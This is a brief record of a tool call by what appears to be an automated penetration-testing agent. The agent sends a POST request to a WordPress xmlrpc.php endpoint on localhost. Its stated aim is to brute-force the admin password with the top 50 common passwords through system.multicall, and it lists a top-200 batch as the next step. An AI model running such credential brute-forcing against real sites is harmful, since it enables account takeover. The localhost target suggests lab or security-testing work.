# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 批量爆破admin用户top50密码via XML-RPC system.multicall","directly_call_identifier":"xmlrpc_multicall_brute_top50_batch1","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32798/xmlrpc.php\", \"method\": \"POST\", \"headers\": \"Content-Type: text/xml\", \"timeout\": 20, \"redirect-times\": 0, \"keyword\": \"isAdmin\", \"regexp-match\": \"isAdmin|\u003cname\u003efaultCode\u003c/name\u003e|\u003cint\u003e403\u003c/int\u003e\", \"show-request\": \"no\"}","next_movements":[{"id":"xmlrpc_brute_top200","op":"doing"}]}
```

